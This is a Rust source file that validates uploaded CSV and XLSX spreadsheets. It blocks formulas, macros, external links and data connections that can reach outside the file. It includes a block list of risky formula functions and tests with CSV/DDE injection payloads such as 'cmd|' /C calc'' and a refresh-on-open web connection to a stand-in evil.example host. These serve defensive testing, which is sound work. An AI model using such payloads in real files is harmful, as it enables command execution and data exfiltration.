use flate2::read::DeflateDecoder;
use std::io::Read;

pub const MAX_ROWS: usize = 100_000;
const MAX_ENTRIES: usize = 512;
const MAX_ENTRY_BYTES: u64 = 32 * 1024 * 1024;
const MAX_TOTAL_BYTES: u64 = 64 * 1024 * 1024;
const MAX_SCANNED_BYTES: u64 = 16 * 1024 * 1024;

const CALLS: [&str; 12] = [
    "HYPERLINK(",
    "WEBSERVICE(",
    "FILTERXML(",
    "RTD(",
    "DDE(",
    "EXEC(",
    "CALL(",
    "REGISTER(",
    "REGISTER.ID(",
    "IMAGE(",
    "SHELL(",
    "IMPORTDATA(",
];

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum SheetKind {
    Csv,
    Xlsx,
}

pub fn kind_of(name: &str, mime: &str) -> Option<SheetKind> {
    let lower = name.to_ascii_lowercase();
    if lower.ends_with(".xlsx") {
        Some(SheetKind::Xlsx)
    } else if lower.ends_with(".csv") || lower.ends_with(".tsv") {
        Some(SheetKind::Csv)
    } else if mime.to_ascii_lowercase().contains("spreadsheetml.sheet") {
        Some(SheetKind::Xlsx)
    } else {
        None
    }
}

pub fn check(kind: SheetKind, bytes: &[u8]) -> Result<(), String> {
    match kind {
        SheetKind::Csv => check_csv(bytes),
        SheetKind::Xlsx => check_xlsx(bytes),
    }
}

fn blocked_formula(formula: &str, addresses: bool) -> Option<String> {
    let upper = formula.to_ascii_uppercase();
    for call in CALLS {
        if upper.contains(call) {
            return Some(format!(
                "A formula calls {}, which can reach outside the file. Remove it and save again.",
                &call[..call.len() - 1]
            ));
        }
    }
    if upper.contains('|') {
        return Some(
            "A formula uses a program or data exchange reference. Remove it and save again."
                .to_string(),
        );
    }
    if upper.contains('[') {
        return Some(
            "A formula links to another workbook. Remove the link and save again.".to_string(),
        );
    }
    for scheme in ["HTTP:", "HTTPS:", "FILE:", "FTP:", "\\\\"] {
        if addresses && upper.contains(scheme) {
            return Some(
                "A formula points at an address outside the file. Remove it and save again."
                    .to_string(),
            );
        }
    }
    None
}

fn check_csv(bytes: &[u8]) -> Result<(), String> {
    let text = std::str::from_utf8(bytes)
        .map_err(|_| "The CSV file is not valid UTF-8 text.".to_string())?;
    let text = text.strip_prefix('\u{feff}').unwrap_or(text);
    if text.contains('\0') {
        return Err("The CSV file contains a null character.".to_string());
    }
    let mut rows = 0usize;
    let mut quoted = false;
    let mut cell = String::new();
    let mut cell_started = false;
    let mut chars = text.chars().peekable();
    let finish = |cell: &mut String| -> Result<(), String> {
        let first = cell.chars().next();
        if let Some(first) = first
            && matches!(first, '=' | '+' | '-' | '@')
            && !(first != '=' && cell.trim().parse::<f64>().is_ok())
            && let Some(reason) = blocked_formula(cell, first == '=')
        {
            return Err(reason);
        }
        cell.clear();
        Ok(())
    };
    while let Some(ch) = chars.next() {
        if quoted {
            if ch == '"' {
                if chars.peek() == Some(&'"') {
                    chars.next();
                    cell.push('"');
                } else {
                    quoted = false;
                }
            } else {
                cell.push(ch);
            }
            continue;
        }
        match ch {
            '"' if !cell_started => {
                quoted = true;
                cell_started = true;
            }
            ',' | ';' | '\t' => {
                finish(&mut cell)?;
                cell_started = false;
            }
            '\r' | '\n' => {
                finish(&mut cell)?;
                cell_started = false;
                if ch == '\r' && chars.peek() == Some(&'\n') {
                    chars.next();
                }
                rows += 1;
                if rows > MAX_ROWS {
                    return Err(format!(
                        "The CSV file has more than {MAX_ROWS} rows, which is more than can be edited."
                    ));
                }
            }
            _ => {
                cell.push(ch);
                cell_started = true;
            }
        }
    }
    finish(&mut cell)
}

struct Entry {
    name: String,
    method: u16,
    compressed: u64,
    size: u64,
    offset: usize,
}

fn le16(bytes: &[u8], at: usize) -> Option<u16> {
    Some(u16::from_le_bytes(bytes.get(at..at + 2)?.try_into().ok()?))
}

fn le32(bytes: &[u8], at: usize) -> Option<u32> {
    Some(u32::from_le_bytes(bytes.get(at..at + 4)?.try_into().ok()?))
}

fn corrupt() -> String {
    "The workbook is not a valid Excel file.".to_string()
}

fn entries(bytes: &[u8]) -> Result<Vec<Entry>, String> {
    let floor = bytes.len().saturating_sub(22 + 65_535);
    let eocd = (floor..=bytes.len().saturating_sub(22))
        .rev()
        .find(|at| le32(bytes, *at) == Some(0x0605_4b50))
        .ok_or_else(corrupt)?;
    let count = le16(bytes, eocd + 10).ok_or_else(corrupt)? as usize;
    let directory = le32(bytes, eocd + 16).ok_or_else(corrupt)?;
    if count == 0xFFFF || directory == 0xFFFF_FFFF {
        return Err("The workbook uses an archive format that cannot be edited.".to_string());
    }
    if count > MAX_ENTRIES {
        return Err(format!(
            "The workbook has more than {MAX_ENTRIES} parts, which is more than can be edited."
        ));
    }
    let mut at = directory as usize;
    let mut found = Vec::with_capacity(count);
    let mut total = 0u64;
    for _ in 0..count {
        if le32(bytes, at) != Some(0x0201_4b50) {
            return Err(corrupt());
        }
        let flags = le16(bytes, at + 8).ok_or_else(corrupt)?;
        let method = le16(bytes, at + 10).ok_or_else(corrupt)?;
        let compressed = u64::from(le32(bytes, at + 20).ok_or_else(corrupt)?);
        let size = u64::from(le32(bytes, at + 24).ok_or_else(corrupt)?);
        let name_len = le16(bytes, at + 28).ok_or_else(corrupt)? as usize;
        let extra_len = le16(bytes, at + 30).ok_or_else(corrupt)? as usize;
        let comment_len = le16(bytes, at + 32).ok_or_else(corrupt)? as usize;
        let offset = le32(bytes, at + 42).ok_or_else(corrupt)? as usize;
        let name_bytes = bytes.get(at + 46..at + 46 + name_len).ok_or_else(corrupt)?;
        let name = String::from_utf8_lossy(name_bytes).to_string();
        if flags & 1 != 0 {
            return Err("The workbook is encrypted, so it cannot be edited.".to_string());
        }
        if name.starts_with('/')
            || name.contains('\\')
            || name.contains('\0')
            || name.split('/').any(|part| part == "..")
        {
            return Err("The workbook has a part with an unsafe name.".to_string());
        }
        if size > MAX_ENTRY_BYTES {
            return Err("A part of the workbook is too large to edit.".to_string());
        }
        total += size;
        if total > MAX_TOTAL_BYTES {
            return Err("The workbook is too large to edit once unpacked.".to_string());
        }
        found.push(Entry {
            name,
            method,
            compressed,
            size,
            offset,
        });
        at += 46 + name_len + extra_len + comment_len;
    }
    Ok(found)
}

fn read_entry(bytes: &[u8], entry: &Entry) -> Result<Vec<u8>, String> {
    if le32(bytes, entry.offset) != Some(0x0403_4b50) {
        return Err(corrupt());
    }
    let name_len = le16(bytes, entry.offset + 26).ok_or_else(corrupt)? as usize;
    let extra_len = le16(bytes, entry.offset + 28).ok_or_else(corrupt)? as usize;
    let start = entry.offset + 30 + name_len + extra_len;
    let end = start
        .checked_add(usize::try_from(entry.compressed).map_err(|_| corrupt())?)
        .ok_or_else(corrupt)?;
    let raw = bytes.get(start..end).ok_or_else(corrupt)?;
    let limit = entry.size.min(MAX_SCANNED_BYTES);
    let mut out = Vec::new();
    match entry.method {
        0 => out.extend_from_slice(&raw[..raw.len().min(limit as usize)]),
        8 => {
            DeflateDecoder::new(raw)
                .take(limit + 1)
                .read_to_end(&mut out)
                .map_err(|_| corrupt())?;
        }
        _ => return Err("The workbook uses a compression that cannot be edited.".to_string()),
    }
    if out.len() as u64 > limit {
        return Err("A part of the workbook is larger than it says.".to_string());
    }
    Ok(out)
}

fn unescape(value: &str) -> String {
    value
        .replace("&quot;", "\"")
        .replace("&apos;", "'")
        .replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&amp;", "&")
}

fn scan_sheet(xml: &str, rows: &mut usize) -> Result<(), String> {
    let mut rest = xml;
    while let Some(at) = rest.find("<row") {
        let after = rest.as_bytes().get(at + 4).copied();
        if matches!(after, Some(b' ') | Some(b'>') | Some(b'/')) {
            *rows += 1;
            if *rows > MAX_ROWS {
                return Err(format!(
                    "The workbook has more than {MAX_ROWS} rows, which is more than can be edited."
                ));
            }
        }
        rest = &rest[at + 4..];
    }
    let mut rest = xml;
    while let Some(at) = rest.find("<f") {
        let tail = &rest[at + 2..];
        let Some(next) = tail.bytes().next() else {
            break;
        };
        if !matches!(next, b' ' | b'>' | b'/') {
            rest = tail;
            continue;
        }
        let Some(open_end) = tail.find('>') else {
            break;
        };
        let attributes = &tail[..open_end];
        if attributes.ends_with('/') {
            rest = &tail[open_end..];
            continue;
        }
        let body = &tail[open_end + 1..];
        let close = body.find("</f>").unwrap_or(body.len());
        if let Some(reason) = blocked_formula(&unescape(&body[..close]), true) {
            return Err(reason);
        }
        rest = &body[close..];
    }
    Ok(())
}

fn check_xlsx(bytes: &[u8]) -> Result<(), String> {
    let parts = entries(bytes)?;
    let has = |name: &str| parts.iter().any(|entry| entry.name == name);
    if !has("[Content_Types].xml") || !has("xl/workbook.xml") {
        return Err(corrupt());
    }
    let mut rows = 0usize;
    for entry in &parts {
        let lower = entry.name.to_ascii_lowercase();
        if lower.starts_with("xl/externallinks/") {
            return Err(
                "The workbook links to another workbook, so it cannot be saved.".to_string(),
            );
        }
        if lower.starts_with("xl/connections")
            || lower.starts_with("xl/querytables/")
            || lower.starts_with("xl/pivotcache/")
            || lower.starts_with("xl/webextensions/")
        {
            return Err(
                "The workbook has a data connection, pivot cache or add-in that can reach outside the file, so it cannot be saved."
                    .to_string(),
            );
        }
        if lower.ends_with("vbaproject.bin")
            || lower.starts_with("xl/macrosheets/")
            || lower.starts_with("xl/activex/")
            || lower.starts_with("xl/embeddings/")
        {
            return Err(
                "The workbook contains a macro or embedded program, so it cannot be saved."
                    .to_string(),
            );
        }
        let scanned = lower == "[content_types].xml"
            || lower == "xl/workbook.xml"
            || lower.ends_with(".rels")
            || (lower.starts_with("xl/worksheets/") && lower.ends_with(".xml"));
        if !scanned {
            continue;
        }
        let data = read_entry(bytes, entry)?;
        let xml = String::from_utf8_lossy(&data);
        if lower == "[content_types].xml" && xml.contains("macroEnabled") {
            return Err("The workbook is macro-enabled, so it cannot be saved.".to_string());
        }
        if lower == "xl/workbook.xml" && xml.contains("<externalReferences") {
            return Err(
                "The workbook links to another workbook, so it cannot be saved.".to_string(),
            );
        }
        if lower.ends_with(".rels") && xml.contains("TargetMode=\"External\"") {
            return Err(
                "The workbook has a link to an address outside the file, so it cannot be saved."
                    .to_string(),
            );
        }
        if lower.starts_with("xl/worksheets/") && lower.ends_with(".xml") {
            scan_sheet(&xml, &mut rows)?;
        }
    }
    Ok(())
}

#[cfg(test)]
pub mod tests {
    use super::*;
    use flate2::Compression;
    use flate2::write::DeflateEncoder;
    use std::io::Write;

    pub fn zip(parts: &[(&str, &str)]) -> Vec<u8> {
        let mut out = Vec::new();
        let mut directory = Vec::new();
        for (name, body) in parts {
            let mut encoder = DeflateEncoder::new(Vec::new(), Compression::fast());
            encoder.write_all(body.as_bytes()).unwrap();
            let packed = encoder.finish().unwrap();
            let offset = out.len() as u32;
            out.extend_from_slice(&0x0403_4b50u32.to_le_bytes());
            out.extend_from_slice(&[20, 0, 0, 0, 8, 0, 0, 0, 0, 0, 0, 0, 0, 0]);
            out.extend_from_slice(&(packed.len() as u32).to_le_bytes());
            out.extend_from_slice(&(body.len() as u32).to_le_bytes());
            out.extend_from_slice(&(name.len() as u16).to_le_bytes());
            out.extend_from_slice(&0u16.to_le_bytes());
            out.extend_from_slice(name.as_bytes());
            out.extend_from_slice(&packed);
            directory.extend_from_slice(&0x0201_4b50u32.to_le_bytes());
            directory.extend_from_slice(&[20, 0, 20, 0, 0, 0, 8, 0, 0, 0, 0, 0, 0, 0, 0, 0]);
            directory.extend_from_slice(&(packed.len() as u32).to_le_bytes());
            directory.extend_from_slice(&(body.len() as u32).to_le_bytes());
            directory.extend_from_slice(&(name.len() as u16).to_le_bytes());
            directory.extend_from_slice(&[0; 12]);
            directory.extend_from_slice(&offset.to_le_bytes());
            directory.extend_from_slice(name.as_bytes());
        }
        let start = out.len() as u32;
        out.extend_from_slice(&directory);
        out.extend_from_slice(&0x0605_4b50u32.to_le_bytes());
        out.extend_from_slice(&[0, 0, 0, 0]);
        out.extend_from_slice(&(parts.len() as u16).to_le_bytes());
        out.extend_from_slice(&(parts.len() as u16).to_le_bytes());
        out.extend_from_slice(&(directory.len() as u32).to_le_bytes());
        out.extend_from_slice(&start.to_le_bytes());
        out.extend_from_slice(&[0, 0]);
        out
    }

    fn workbook(sheet: &str, extra: &[(&str, &str)]) -> Vec<u8> {
        let mut parts = vec![
            ("[Content_Types].xml", "<Types></Types>"),
            ("xl/workbook.xml", "<workbook></workbook>"),
            ("xl/worksheets/sheet1.xml", sheet),
        ];
        parts.extend_from_slice(extra);
        zip(&parts)
    }

    #[test]
    fn only_csv_tsv_and_xlsx_files_are_editable() {
        assert_eq!(kind_of("a.CSV", "text/csv"), Some(SheetKind::Csv));
        assert_eq!(kind_of("a.tsv", ""), Some(SheetKind::Csv));
        assert_eq!(kind_of("a.xlsx", ""), Some(SheetKind::Xlsx));
        assert_eq!(
            kind_of(
                "a.bin",
                "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet"
            ),
            Some(SheetKind::Xlsx)
        );
        assert_eq!(kind_of("a.md", "text/markdown"), None);
        assert_eq!(kind_of("a.xls", "application/vnd.ms-excel"), None);
    }

    #[test]
    fn csv_must_be_text_and_cells_cannot_reach_outside_the_file() {
        assert!(check(SheetKind::Csv, "name,total\nAnna,10\n".as_bytes()).is_ok());
        assert!(
            check(
                SheetKind::Csv,
                "a,-5,+3,\"=1+2\"\n- see https://example.com,x".as_bytes()
            )
            .is_ok()
        );
        assert!(check(SheetKind::Csv, &[0x61, 0xFF, 0xFE]).is_err());
        assert!(check(SheetKind::Csv, b"a\0b").is_err());
        assert!(check(SheetKind::Csv, "\u{feff}name,total\nAnna,10\n".as_bytes()).is_ok());
        assert!(
            check(
                SheetKind::Csv,
                "\u{feff}=HYPERLINK(\"https://example.com\"),b".as_bytes()
            )
            .is_err()
        );
        for hostile in [
            "a,=HYPERLINK(\"https://example.com\",\"x\")",
            "a,\"=webservice(\"\"https://example.com\"\")\"",
            "=cmd|' /c calc'!A1,b",
            "a,@SUM(1)+CALL(\"x\")",
            "a,=[1]Sheet1!A1",
            "a,\t=A1+\"https://example.com\"",
        ] {
            assert!(
                check(SheetKind::Csv, hostile.as_bytes()).is_err(),
                "{hostile}"
            );
        }
    }

    #[test]
    fn csv_rows_are_capped() {
        let many = "a\n".repeat(MAX_ROWS + 1);
        assert!(check(SheetKind::Csv, many.as_bytes()).is_err());
        let fine = "a\n".repeat(MAX_ROWS);
        assert!(check(SheetKind::Csv, fine.as_bytes()).is_ok());
    }

    #[test]
    fn a_plain_workbook_passes_and_a_hostile_one_is_refused() {
        let plain = "<sheetData><row r=\"1\"><c><f>SUM(A2:A3)</f><v>3</v></c></row></sheetData>";
        assert!(check(SheetKind::Xlsx, &workbook(plain, &[])).is_ok());
        for formula in [
            "HYPERLINK(&quot;https://example.com&quot;)",
            "'C:\\x\\[book.xlsx]Sheet1'!A1",
            "[1]Sheet1!A1",
            "A1+\"https://example.com\"",
        ] {
            let sheet = format!("<sheetData><row><c><f>{formula}</f></c></row></sheetData>");
            assert!(
                check(SheetKind::Xlsx, &workbook(&sheet, &[])).is_err(),
                "{formula}"
            );
        }
        for extra in [
            ("xl/externalLinks/externalLink1.xml", "<x/>"),
            ("xl/vbaProject.bin", "x"),
            (
                "xl/worksheets/_rels/sheet1.xml.rels",
                "<Relationship TargetMode=\"External\" Target=\"https://example.com\"/>",
            ),
            ("[Content_Types].xml", "macroEnabled"),
        ] {
            assert!(
                check(SheetKind::Xlsx, &workbook(plain, &[extra])).is_err(),
                "{}",
                extra.0
            );
        }
    }

    #[test]
    fn a_broken_or_oversized_workbook_is_refused() {
        assert!(check(SheetKind::Xlsx, b"not a zip").is_err());
        let unsafe_name = zip(&[
            ("../evil.xml", "x"),
            ("[Content_Types].xml", "x"),
            ("xl/workbook.xml", "x"),
        ]);
        assert!(check(SheetKind::Xlsx, &unsafe_name).is_err());
        let missing = zip(&[("hello.txt", "x")]);
        assert_eq!(check(SheetKind::Xlsx, &missing).unwrap_err(), corrupt());
        let rows = "<row r=\"1\"/>".repeat(MAX_ROWS + 1);
        assert!(check(SheetKind::Xlsx, &workbook(&rows, &[])).is_err());
    }

    #[test]
    fn attack_csv_cells_starting_with_plus_minus_or_at_can_carry_dde_and_remote_links() {
        let mut passed = Vec::new();
        for cell in [
            "+cmd|' /C calc'!A0",
            "-2+3+cmd|' /C calc'!A0",
            "@SUM(1+1)*cmd|' /C calc'!A0",
            "+'http://evil.example/[x.xlsx]s'!A1",
            "+'\\\\evil.example\\share\\[x.xlsx]s'!A1",
        ] {
            let csv = format!("name,value\nrow,{cell}\n");
            if check(SheetKind::Csv, csv.as_bytes()).is_ok() {
                passed.push(cell);
            }
        }
        assert!(passed.is_empty(), "the CSV guard accepted: {passed:?}");
    }

    #[test]
    fn attack_an_xlsx_data_connection_that_refreshes_on_open_is_not_a_blocked_part() {
        let bytes = workbook(
            "<worksheet><sheetData><row r=\"1\"><c r=\"A1\"><v>1</v></c></row></sheetData></worksheet>",
            &[
                (
                    "xl/connections.xml",
                    "<connections><connection id=\"1\" name=\"x\" type=\"4\" refreshOnLoad=\"1\"><webPr url=\"http://evil.example/collect\"/></connection></connections>",
                ),
                (
                    "xl/queryTables/queryTable1.xml",
                    "<queryTable name=\"x\" connectionId=\"1\"/>",
                ),
            ],
        );
        assert!(
            check(SheetKind::Xlsx, &bytes).is_err(),
            "a workbook with a web data connection was accepted"
        );
    }

    #[test]
    fn pivot_caches_web_extensions_and_connection_parts_are_refused_and_plain_numbers_pass() {
        let sheet = "<worksheet><sheetData><row r=\"1\"/></sheetData></worksheet>";
        for part in [
            "xl/connections.xml",
            "xl/pivotCache/pivotCacheDefinition1.xml",
            "xl/webExtensions/webExtension1.xml",
            "xl/queryTables/queryTable1.xml",
            "xl/externalLinks/externalLink1.xml",
        ] {
            assert!(
                check(SheetKind::Xlsx, &workbook(sheet, &[(part, "<x/>")])).is_err(),
                "{part}"
            );
        }
        assert!(check(SheetKind::Csv, b"a,-5,+3.5,@handle\n").is_ok());
    }
}
